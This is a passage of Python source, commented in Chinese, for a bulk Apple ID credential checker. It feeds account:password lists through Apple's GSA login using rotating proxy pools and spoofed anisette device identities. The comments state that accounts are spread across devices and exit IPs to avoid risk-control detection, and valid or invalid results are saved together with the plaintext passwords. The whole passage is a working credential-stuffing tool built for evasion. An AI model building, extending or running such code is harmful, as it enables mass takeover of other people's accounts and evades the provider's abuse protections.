    entered incorrectly），面板显示"已失效"，看起来像账号失效，实际一行
    请求都没到 SRP 阶段。这里提前拦下，不消耗设备与出口。
    只拦"整行账号里还留着分隔符"这一种特征，其它输入照原样提交。
    """
    if '---' in account and not password:
        return 'three dashes instead of four: the whole line was read as account'
    if any(ord(character) < 32 for character in account + password):
        return 'control character in account line'
    if len(account) > 4096 or len(password) > 4096:
        return 'field too long'
    return None


def _bump_usage(device_root, counts):
    """每个工作包合并写一次设备计数，并用进程锁防止覆盖。"""
    if not device_root or not counts:
        return
    import portalocker
    path = Path(device_root) / 'usage.json'
    path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    lock = path.with_suffix('.lock')
    try:
        with portalocker.Lock(str(lock), mode='a+', timeout=10):
            try:
                data = json.loads(path.read_text('utf-8')) if path.exists() else {}
            except (OSError, ValueError):
                data = {}
            for slot, count in counts.items():
                key = str(int(slot))
                data[key] = int(data.get(key) or 0) + int(count)
            atomic_json(path, data)
    except (OSError, portalocker.exceptions.LockException):
        pass


def record_device_registration(device_root, slot, proxy, model=''):
    """Persist the first observed registration facts for one device slot.

    Each slot owns a separate file, so worker processes cannot overwrite one
    another's history. O_EXCL also preserves the original time and proxy when
    the same device is reused by later tasks.
    """
    if not device_root:
        return False
    directory = Path(device_root) / 'registrations'
    path = directory / f'{int(slot):03d}.json'
    try:
        directory.mkdir(mode=0o700, parents=True, exist_ok=True)
        descriptor = os.open(path, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
        value = {'slot': int(slot), 'proxy': str(proxy or ''), 'model': str(model or ''),
                 'at': time.strftime('%Y-%m-%d %H:%M:%S'), 'ts': time.time()}
        with os.fdopen(descriptor, 'w', encoding='utf-8') as handle:
            json.dump(value, handle, ensure_ascii=False, separators=(',', ':'))
        return True
    except FileExistsError:
        return False
    except (OSError, TypeError, ValueError):
        return False


def execute_auth_unit(directory, descriptor, stop, proxy_pool=None):
    """真实认证执行入口：任何异常都落成 done.json，避免节点只看到"进程退出"。

    device_mode=lease 走设备租约池（独占/次数上限/池空自注册/完成即回收）；
    默认仍走旧的按槽位预分配实现，便于对照与回滚。
    """
    try:
        if (descriptor.get('device_mode') or 'slot') == 'lease':
            _execute_auth_unit_lease(directory, descriptor, stop, proxy_pool=proxy_pool)
        else:
            _execute_auth_unit(directory, descriptor, stop, proxy_pool=proxy_pool)
    except Exception as exc:                                       # noqa: BLE001
        atomic_json(Path(directory) / 'done.json',
                    {'ok': False, 'processed': 0,
                     'error': f'{type(exc).__name__}: {exc}'[:300]})


def _execute_auth_unit(directory, descriptor, stop, proxy_pool=None):
    from concurrent.futures import ThreadPoolExecutor
    from collections import Counter
    import sys

    directory = Path(directory)
    started = time.time()
    output_path = directory / 'results.jsonl'
    DevicePool, gsa_check, result_bucket = _load_fastcheck()
    proxy = descriptor.get('proxy')
    proxies = []
    if descriptor.get('proxy_api') and proxy_pool is None:
        from fastcheck.proxy_pool import fetch_proxies
        scheme = descriptor.get('proxy_scheme') or 'socks5h'
        # 一次多提几条，包内按账号分摊：一条隧道只承担一个账号，
        # 比整包共用一条出口的失败率低得多。上限 1000 避免把配额一次抽干。
        worker_count = max(1, int(descriptor.get('threads') or 1))
        demand = min(1000, max(int(descriptor.get('rows') or 0), worker_count * 4, 20))
        try:
            proxies = fetch_proxies(descriptor['proxy_api'], demand,
                                    scheme=None if scheme == 'http' else scheme)
        except Exception:                                          # noqa: BLE001
            proxies = []
        proxy = proxies[0] if proxies else None
    elif not proxy:
        proxy = None
    origin = descriptor.get('origin') or 'https://new.ani.sidestore.io'
    device_root = descriptor.get('device_root')
    capacity = int(descriptor.get('device_pool_capacity') or
                   descriptor.get('device_capacity') or 8)
    configured_slots = descriptor.get('device_slots')
    if isinstance(configured_slots, list) and configured_slots:
        slot_ids = [max(1, min(capacity, int(value))) for value in configured_slots]
    else:
        slot_ids = list(range(1, capacity + 1))
    timeout = float(descriptor.get('timeout') or 20)
    retries = max(0, int(descriptor.get('retries') or 0))
    workers = max(1, int(descriptor.get('threads') or 1))
    debug_enabled = _proxy_debug_enabled(descriptor)
    debug_path = (descriptor.get('_proxy_debug_path') or
                  str(directory / 'proxy-debug.jsonl')) if debug_enabled else None
    exit_ip_debug = _ProxyExitIpDebug(debug_path) if debug_enabled else None
    counters = Counter()
    processed = 0
    last_progress = time.monotonic()

    pool = DevicePool(device_root, origin, max_devices=capacity)
    from fastcheck.workers import device_profile
    if debug_enabled:
        _write_proxy_debug(debug_path, 'worker_start',
                           rows=int(descriptor.get('rows') or 0),
                           first_row=int(descriptor.get('first_row') or 1),
                           threads=workers, retries=retries, timeout=timeout,
                           slots=slot_ids, credentials_recorded=False)

    # 一个包内把账号摊到所有设备上：一台设备只承担 rows/capacity 条，
    # 比固定用 1 号设备更分散，明显降低单设备被风控的概率。
    identities, infos, device_labels = {}, {}, {}
    for index in slot_ids:
        bootstrap_before = _proxy_pool_snapshot(proxy_pool) if debug_enabled else {}
        bootstrap_started = time.monotonic() if debug_enabled else None
        bootstrap_lease = proxy_pool.acquire(wait=2.0) if proxy_pool is not None else None
        bootstrap_proxy = bootstrap_lease[0] if bootstrap_lease is not None else proxy
        bootstrap_identity = (_proxy_identity(bootstrap_proxy) if debug_enabled else
                              {'endpoint': '', 'host': '', 'port': None})
        if debug_enabled and proxy_pool is not None and bootstrap_lease is None:
            _write_proxy_debug(
                debug_path, 'bootstrap_pool_empty', slot=index,
                wait_ms=round((time.monotonic() - bootstrap_started) * 1000, 2),
                pool_before=bootstrap_before, pool_after=_proxy_pool_snapshot(proxy_pool))
        if descriptor.get('proxy_api') and not bootstrap_proxy:
            infos[index] = None
            identities[index] = None
            continue
        try:
            base_info = pool.info(timeout, proxy=bootstrap_proxy, provider_direct=True)
            profile = device_profile(pool, index)
            infos[index] = dict(base_info, client_info=profile['client_info'],
                                user_agent=profile['user_agent'])
            inspected = pool.inspect(index)
            ready = inspected['state'] == 'ready'
            device_labels[index] = _device_id_label(inspected.get('device_id'))
            identities[index] = pool.fetch_headers(index, infos[index], max(timeout, 40),
                                                   registered=ready, proxy=bootstrap_proxy,
                                                   provider_direct=True)
            refreshed = pool.inspect(index)
            device_labels[index] = (_device_id_label(refreshed.get('device_id')) or
                                    device_labels[index])
            if not ready and refreshed['state'] == 'ready':
                record_device_registration(device_root, index, bootstrap_proxy,
                                           profile.get('model', ''))
            if proxy_pool is not None:
                proxy_pool.release(bootstrap_lease, healthy=True)
        except Exception as exc:                                   # noqa: BLE001
            infos[index] = None
            identities[index] = None
            if proxy_pool is not None:
                proxy_pool.release(bootstrap_lease, healthy=False)
            if debug_enabled:
                _write_proxy_debug(
                    debug_path, 'bootstrap_error', slot=index,
                    wait_ms=round((time.monotonic() - bootstrap_started) * 1000, 2),
                    endpoint=bootstrap_identity['endpoint'],
                    host=bootstrap_identity['host'], port=bootstrap_identity['port'],
                    error_type=type(exc).__name__, detail=_proxy_debug_detail(exc),
                    pool_before=bootstrap_before,
                    pool_after=_proxy_pool_snapshot(proxy_pool))

    def proxy_for(index):
        if proxy_pool is not None:
            lease = proxy_pool.acquire(wait=1.0)
            return (lease[0] if lease is not None else None), lease
        if not proxies:
            return proxy, None
        return proxies[index % len(proxies)], None

    def retryable_transport(result):
        try:
            http = int(result.get('http'))
        except (TypeError, ValueError):
            http = None
        # 只有没拿到 HTTP 响应（0）或服务不可用（503）才换出口重试。
        return http in (0, 503)

    def auth_result_bucket(result):
        try:
            http = int(result.get('http'))
        except (TypeError, ValueError):
            http = None
        if http in (0, 503):
            return 'timeout'
        bucket = result_bucket(result)
        # 认证核心不保留模糊分类：已知业务结果照常展示，其余异常归失效。
        return 'invalid' if bucket in ('undetermined', 'unknown') else bucket

    def one(row, index, line):
        if stop.is_set():
            return row, line, {'status': 'unknown', 'kind': 'stopped'}
        account, password = _split_account(line)
        account_started = time.time()
        slot_id, account_prefix = _slot_for_account(account, slot_ids)
        # 空白行仍是输入文件中的一条记录，但不应触发真实认证请求。
        # 作为未判断结果落盘，保证小包按描述的 rows 正常完成。
        if not line.strip():
            return row, line, {'status': 'undetermined', 'kind': 'blank_record',
                               'slot': slot_id, 'device_key': account_prefix, 'elapsed': 0}
        problem = _input_problem(account, password)
        if problem:
            # 输入格式问题不是 Apple 的答复，不能落成 -20970 那种"已失效"。
            return row, line, {'status': 'undetermined', 'kind': 'format_error',
                               'stage': 'input', 'http': None, 'detail': problem,
                               'slot': slot_id, 'device_key': account_prefix, 'elapsed': 0}
        identity = identities.get(slot_id)
        result = None
        previous_proxy = {'endpoint': '', 'host': '', 'port': None}
        had_timeout = False
        # 用户设置的重试次数仍是唯一上限；节点池只负责每次重试换出口，
        # 不会在“0 次重试”时暗中多发请求。
        attempt_limit = retries + 1
        for attempt in range(attempt_limit):
            acquire_before = _proxy_pool_snapshot(proxy_pool) if debug_enabled else {}
            acquire_started = time.monotonic() if debug_enabled else None
            account_proxy, lease = proxy_for(index + attempt)
            acquire_ms = (round((time.monotonic() - acquire_started) * 1000, 2)
                          if debug_enabled else None)
            current_proxy = (_proxy_identity(account_proxy) if debug_enabled else
                             {'endpoint': '', 'host': '', 'port': None})
            switch = {
                'previous_endpoint': previous_proxy['endpoint'],
                'host_changed': (previous_proxy['host'] != current_proxy['host']
                                 if previous_proxy['host'] else None),
                'port_changed': (previous_proxy['port'] != current_proxy['port']
                                 if previous_proxy['port'] is not None else None),
                'pair_changed': (previous_proxy['endpoint'] != current_proxy['endpoint']
                                 if previous_proxy['endpoint'] else None),
            }
            if descriptor.get('proxy_api') and not account_proxy:
                result = {'status': 'error', 'kind': 'proxy', 'http': 0,
                          'stage': 'init', 'detail': '代理池暂时无可用出口'}
                had_timeout = True
                if debug_enabled:
                    _write_proxy_debug(
                        debug_path, 'pool_empty', row=row, slot=slot_id,
                        attempt=attempt, attempt_limit=attempt_limit,
                        request_sent=False, acquire_ms=acquire_ms, **switch,
                        pool_before=acquire_before,
                        pool_after=_proxy_pool_snapshot(proxy_pool))
                continue
            request_started = time.monotonic() if debug_enabled else None
            try:
                if identity is None:
                    # 预取失败的槽位在这里补一次
                    info = pool.info(timeout, proxy=account_proxy, provider_direct=True)
                    ready = pool.inspect(slot_id)['state'] == 'ready'
                    profile = device_profile(pool, slot_id)
                    info = dict(info, client_info=profile['client_info'],
                                user_agent=profile['user_agent'])
                    identity = pool.fetch_headers(slot_id, info, max(timeout, 40),
                                                  registered=ready, proxy=account_proxy,
                                                  provider_direct=True)
                    if not ready and pool.inspect(slot_id)['state'] == 'ready':
                        record_device_registration(device_root, slot_id, account_proxy,
                                                   profile.get('model', ''))
                # 换 IP 重试由节点池处理，协议层每次只使用当前出口一次。
                result = gsa_check(account, password, account_proxy, timeout=timeout,
                                   retries=0 if proxy_pool is not None else retries,
                                   cancel=stop.is_set, identity=identity)
            except Exception as exc:                               # noqa: BLE001
                result = {'status': 'error', 'kind': type(exc).__name__, 'http': 0,
                          'stage': 'init', 'detail': str(exc)[:180]}
            request_ms = (round((time.monotonic() - request_started) * 1000, 2)
                          if debug_enabled else None)
            transport_failed = retryable_transport(result)
            try:
                result_http = int(result.get('http'))
            except (TypeError, ValueError):
                result_http = None
            healthy_exit = result_http == 200
            if proxy_pool is not None:
                proxy_pool.release(lease, healthy=healthy_exit)
            if debug_enabled and transport_failed:
                debug_event = 'timeout_attempt'
                exit_ip_debug.submit(
                    account_proxy, debug_event, row=row, slot=slot_id,
                    attempt=attempt, attempt_limit=attempt_limit,
                    previous_endpoint=previous_proxy['endpoint'],
                    port_changed=switch['port_changed'],
                    pair_changed=switch['pair_changed'])
                _write_proxy_debug(
                    debug_path, debug_event,
                    row=row, slot=slot_id, attempt=attempt, attempt_limit=attempt_limit,
                    request_sent=True, acquire_ms=acquire_ms, request_ms=request_ms,
                    endpoint=current_proxy['endpoint'], host=current_proxy['host'],
                    port=current_proxy['port'], **switch, http=result_http,
                    status=str(result.get('status') or ''), kind=str(result.get('kind') or ''),
                    stage=str(result.get('stage') or ''),
                    detail=_proxy_debug_detail(result.get('detail')),
                    retryable=transport_failed,
                    lease_reused=bool(lease and int(lease[2]) > 0),
                    release='reusable' if healthy_exit else 'discarded',
                    pool_before=acquire_before, pool_after=_proxy_pool_snapshot(proxy_pool))
            if transport_failed:
                had_timeout = True
            previous_proxy = current_proxy
            if not transport_failed or attempt + 1 >= attempt_limit:
                result['_proxy_retries'] = attempt
                break
        if result is None:
            result = {'status': 'error', 'kind': 'proxy', 'http': 0,
                      'stage': 'init', 'detail': '代理池未返回结果', '_proxy_retries': 0}
        result['elapsed'] = round(time.time() - account_started, 2)
        result['slot'] = slot_id
        result['device_key'] = account_prefix
        if debug_enabled and auth_result_bucket(result) == 'timeout':
            _write_proxy_debug(
                debug_path, 'final_timeout', row=row, slot=slot_id,
                recorded_retries=int(result.get('_proxy_retries') or 0),
                configured_retries=retries, http=result.get('http'),
                kind=str(result.get('kind') or ''), stage=str(result.get('stage') or ''),
                detail=_proxy_debug_detail(result.get('detail')),
                last_endpoint=previous_proxy['endpoint'],
                pool=_proxy_pool_snapshot(proxy_pool))
        return row, line, result

    stop_flag = stop
    output_digest = hashlib.sha256()
    usage_counts = Counter()
    with (directory / 'input.part').open('r', encoding='utf-8', errors='replace') as source, output_path.open('wb') as output:
        output_path.chmod(0o600)
        first_row = int(descriptor.get('first_row') or 1)
        with ThreadPoolExecutor(max_workers=workers) as workers_pool:
            # 只保留 2×线程数的在途 Future；分片上限调到 10 万时也不会
            # 同时构造 10 万个 Future 和 10 万份账号对象。
            pending = deque()
            index = 0
            exhausted = False
            while not exhausted or pending:
                if stop_flag.is_set():
                    raise InterruptedError('租约失效或节点关闭')
                while not exhausted and len(pending) < workers * 2:
                    line = source.readline()
                    if line == '':
                        exhausted = True
                        break
                    line = line.rstrip('\r\n')
                    pending.append(workers_pool.submit(one, first_row + index, index, line))
                    index += 1
                if not pending:
                    continue
                future = pending.popleft()
                row, line, result = future.result()
                status = auth_result_bucket(result)
                counters[status] += 1
                processed += 1
                # sha256/bytes 是总控的必需字段（结果完整性校验），认证模式同样补齐
                raw_line = line.encode('utf-8')
                account, password = _split_account(line)
                device = result.get('slot') or slot_ids[(row - first_row) % len(slot_ids)]
                business_code = result.get('apple_ec')
                if business_code is None and result.get('kind') == 'format_error':
                    # 面板"结果码"直接显示 format_error，避免和 Apple 的 -20970 混淆。
                    business_code = 'format_error'
                if business_code is None:
                    business_code = (result.get('detail') or result.get('kind') or '')[:180]
                record = {'row': row, 'account': account, 'password': password, 'status': status,
                          'sha256': hashlib.sha256(raw_line).hexdigest(), 'bytes': len(raw_line),
                          'stage': result.get('stage') or '', 'http': result.get('http'),
                          'code': str(business_code)[:180],
                          'protocol': 'GSA',
                          'device': device,
                          'device_key': result.get('device_key') or '',
                          'device_label': device_labels.get(device, ''),
                          'elapsed': result.get('elapsed'),
                          'attempts': int(result.get('_proxy_retries') or 0)}
                encoded = (json.dumps(record, separators=(',', ':')) + '\n').encode()
                output.write(encoded)
                output_digest.update(encoded)
                usage_counts[device] += 1
                now = time.monotonic()
                if now - last_progress >= 0.25:
                    # The node agent tails this local file once per second and
                    # sends one bounded batch.  Flush here without any network
                    # work in the worker process.
                    output.flush()
                    atomic_json(directory / 'progress.json',
                                {'processed': processed, 'started': started,
                                 'counts': dict(counters)})
                    last_progress = now

    if processed != int(descriptor.get('rows') or 0):
        raise ValueError('输入条数和工作包描述不一致')
    _bump_usage(device_root, usage_counts)
    atomic_json(directory / 'progress.json',
                {'processed': processed, 'started': started,
                 'counts': dict(counters)})
    atomic_json(directory / 'done.json',
                {'ok': True, 'processed': processed, 'counts': dict(counters),
                 'checksum': output_digest.hexdigest(),
                 'elapsed': time.time() - started})
    if debug_enabled:
        exit_ip_debug.close()
        _write_proxy_debug(debug_path, 'worker_stop', ok=True, processed=processed,
                           counts=dict(counters), pool=_proxy_pool_snapshot(proxy_pool),
                           exit_ip_probe=exit_ip_debug.snapshot())


def _execute_auth_unit_lease(directory, descriptor, stop, proxy_pool=None):
    """设备租约池版认证执行器。

    与旧实现的四点差别（其余口径保持不变）：
      1. 设备独占：一个线程借用一台设备，验证结束才归还，池内带时间戳；
      2. 次数上限：一台设备用满 device_use_limit（默认 9）次即丢弃、释放槽位；
      3. 池空自注册：取设备的线程发现没有可用设备就自己注册一台，注册完直接自用；
      4. 完成即回收（FIRST_COMPLETED），不做按提交顺序的队头等待；
         代理池空只退避等待，不再落成"一条请求都没发"的失败结果。
    """
    from concurrent.futures import ThreadPoolExecutor, FIRST_COMPLETED, wait as wait_first
    from collections import Counter

    directory = Path(directory)
    started = time.time()
    output_path = directory / 'results.jsonl'
    DevicePool, gsa_check, result_bucket = _load_fastcheck()
    from fastcheck.device_lease import DeviceLeasePool
    from fastcheck.workers import device_profile

    origin = descriptor.get('origin') or 'https://new.ani.sidestore.io'
    device_root = descriptor.get('device_root')
    threads = max(1, int(descriptor.get('threads') or 1))
    rows = int(descriptor.get('rows') or 0)
    first_row = int(descriptor.get('first_row') or 1)
    timeout = float(descriptor.get('timeout') or 20)
    retries = max(0, int(descriptor.get('retries') or 0))
    fixed_proxy = descriptor.get('proxy')
    # 池容量默认跟随线程数：一台设备同一时刻只服务一个线程，容量小于线程数
    # 时吞吐天花板就是 容量/单条耗时，与线程数无关。
    capacity = int(descriptor.get('device_pool_capacity')
                   or descriptor.get('device_capacity') or threads)
    capacity = max(1, min(capacity, 4096))
    use_limit = max(1, int(descriptor.get('device_use_limit') or 9))
    cooldown = max(0.0, float(descriptor.get('device_cooldown') or 0.0))
    warmup = int(descriptor.get('device_warmup') or min(capacity, max(2, threads // 8)))
    device_wait = float(descriptor.get('device_wait') or 60.0)
    proxy_wait = float(descriptor.get('proxy_wait') or 3.0)

    pool = DevicePool(device_root, origin, max_devices=capacity)
    counters = Counter()
    processed = 0
    last_progress = time.monotonic()

    def register_slot(slot):
        """注册一台设备：拿一条临时出口做 anisette 往返，完事立刻还回去。"""
        lease = proxy_pool.acquire(wait=10.0) if proxy_pool is not None else None
        proxy = lease[0] if lease is not None else fixed_proxy
        if descriptor.get('proxy_api') and not proxy:
            raise RuntimeError('proxy pool empty during device registration')
        try:
            info = pool.info(timeout, proxy=proxy, provider_direct=True)
            profile = device_profile(pool, slot)
            info = dict(info, client_info=profile['client_info'],
                        user_agent=profile['user_agent'])
            ready = pool.inspect(slot)['state'] == 'ready'
            identity = pool.fetch_headers(slot, info, max(timeout, 40), registered=ready,
                                          proxy=proxy, provider_direct=True)
            if not ready and pool.inspect(slot)['state'] == 'ready':
                record_device_registration(device_root, slot, proxy, profile.get('model', ''))
            return identity
        finally:
            if proxy_pool is not None and lease is not None:
                proxy_pool.release(lease, healthy=True)

    leases = DeviceLeasePool(capacity=capacity, register=register_slot, use_limit=use_limit,
                             cooldown=cooldown, warmup=warmup, log=None)
    leases.start()

    def acquire_proxy():
        if proxy_pool is not None:
            lease = proxy_pool.acquire(wait=proxy_wait)
            return (lease[0] if lease is not None else None), lease
        return fixed_proxy, None

    def transport_ok(result):
        """只有"压根没拿到响应"才算出口坏；业务码(4xx/3xx)不动出口。"""
        try:
            http = int(result.get('http'))
        except (TypeError, ValueError):
            return False
        return http not in (0, None)

    def one(row, index, line):
        account, password = _split_account(line)
        account_started = time.time()
        if stop.is_set():
            return row, line, {'status': 'unknown', 'kind': 'stopped'}
        if not line.strip():
            return row, line, {'status': 'undetermined', 'kind': 'blank_record', 'elapsed': 0}
        problem = _input_problem(account, password)
        if problem:
            return row, line, {'status': 'undetermined', 'kind': 'format_error',
                               'stage': 'input', 'http': None, 'detail': problem, 'elapsed': 0}
        slot, identity = leases.acquire(wait=device_wait)
        if slot is None:
            return row, line, {'status': 'error', 'kind': 'device', 'http': 0,
                               'stage': 'device_lease', 'detail': '设备池无可用设备',
                               'elapsed': round(time.time() - account_started, 2)}
        result = None
        attempt = 0
        verifications = 0
        try:
            while not stop.is_set():
                proxy, lease = acquire_proxy()
                if descriptor.get('proxy_api') and not proxy:
                    # 空池不是结论：退避后重新取，既不算 attempt 也不落盘
                    if stop.wait(0.05):
                        break
                    continue
                try:
                    result = gsa_check(account, password, proxy, timeout=timeout,
                                       retries=0, cancel=stop.is_set, identity=identity)
                except Exception as exc:                           # noqa: BLE001
                    result = {'status': 'error', 'kind': type(exc).__name__, 'http': 0,
                              'stage': 'init', 'detail': str(exc)[:180]}
                finally:
                    if lease is not None:
                        proxy_pool.release(lease, healthy=transport_ok(result or {}))
                attempt += 1
                verifications += 1
                if not retryable_transport(result) or attempt > retries:
                    break
            if result is None:
                result = {'status': 'unknown', 'kind': 'stopped'}
        finally:
            # 还设备：第 use_limit 次由池自己丢弃，否则带时间戳回池
            leases.release(slot, ok=bool(result))

        result['elapsed'] = round(time.time() - account_started, 2)
        result['slot'] = slot
        result['_proxy_retries'] = max(0, attempt - 1)
        return row, line, result

    def retryable_transport(result):
        try:
            http = int(result.get('http'))
        except (TypeError, ValueError):
            http = None
        return http in (0, 503)

    def flush(result_rows, output, digest, usage):
        for row, line, result in result_rows:
            account, password = _split_account(line)
            status = result_bucket(result) if result.get('status') not in (
                'unknown', 'error') else (result.get('kind') or 'error')
            business_code = result.get('apple_ec')
            if business_code is None:
                business_code = (result.get('detail') or result.get('kind') or '')[:180]
            raw = line.encode('utf-8')
            record = {'row': row, 'account': account, 'password': password, 'status': status,
                      'sha256': hashlib.sha256(raw).hexdigest(), 'bytes': len(raw),
                      'stage': result.get('stage') or '', 'http': result.get('http'),
                      'code': str(business_code)[:180], 'protocol': 'GSA',
                      'device': result.get('slot') or 0, 'device_key': '',
                      'device_label': '', 'elapsed': result.get('elapsed'),
                      'attempts': int(result.get('_proxy_retries') or 0)}
            encoded = (json.dumps(record, separators=(',', ':')) + '\n').encode()
            output.write(encoded)
            digest.update(encoded)
            usage[record['device']] += 1
            counters[status] += 1
        return len(result_rows)

    output_digest = hashlib.sha256()
    usage_counts = Counter()
    exhausted = False
    index = 0
    try:
        with (directory / 'input.part').open('r', encoding='utf-8', errors='replace') as source, \
                output_path.open('wb') as output:
            output_path.chmod(0o600)
            with ThreadPoolExecutor(max_workers=threads) as workers_pool:
                inflight = set()
                while not stop.is_set() and (not exhausted or inflight):
                    while not exhausted and len(inflight) < threads * 2 and index < rows:
                        line = source.readline()
                        if line == '':
                            exhausted = True
                            break
                        inflight.add(workers_pool.submit(one, first_row + index, index,
                                                         line.rstrip('\r\n')))
                        index += 1
                    if not inflight:
                        break
                    finished, inflight = wait_first(inflight, timeout=0.5,
                                                    return_when=FIRST_COMPLETED)
                    if not finished:
                        continue
                    batch = [fut.result() for fut in finished]
                    processed += flush(batch, output, output_digest, usage_counts)
                    now = time.monotonic()
                    if now - last_progress >= 0.25:
                        output.flush()
                        atomic_json(directory / 'progress.json',
                                    {'processed': processed, 'started': started,
                                     'counts': dict(counters),
                                     'devices': leases.snapshot()})
                        last_progress = now
    finally:
        leases.stop()

    if processed != rows:
        raise ValueError('输入条数和工作包描述不一致')
    _bump_usage(device_root, usage_counts)
    atomic_json(directory / 'progress.json',
                {'processed': processed, 'started': started, 'counts': dict(counters),
                 'devices': leases.snapshot()})
    atomic_json(directory / 'done.json',
                {'ok': True, 'processed': processed, 'counts': dict(counters),
                 'checksum': output_digest.hexdigest(), 'elapsed': time.time() - started,
                 'devices': leases.snapshot(),
                 'device_mode': 'lease', 'capacity': capacity, 'use_limit': use_limit})
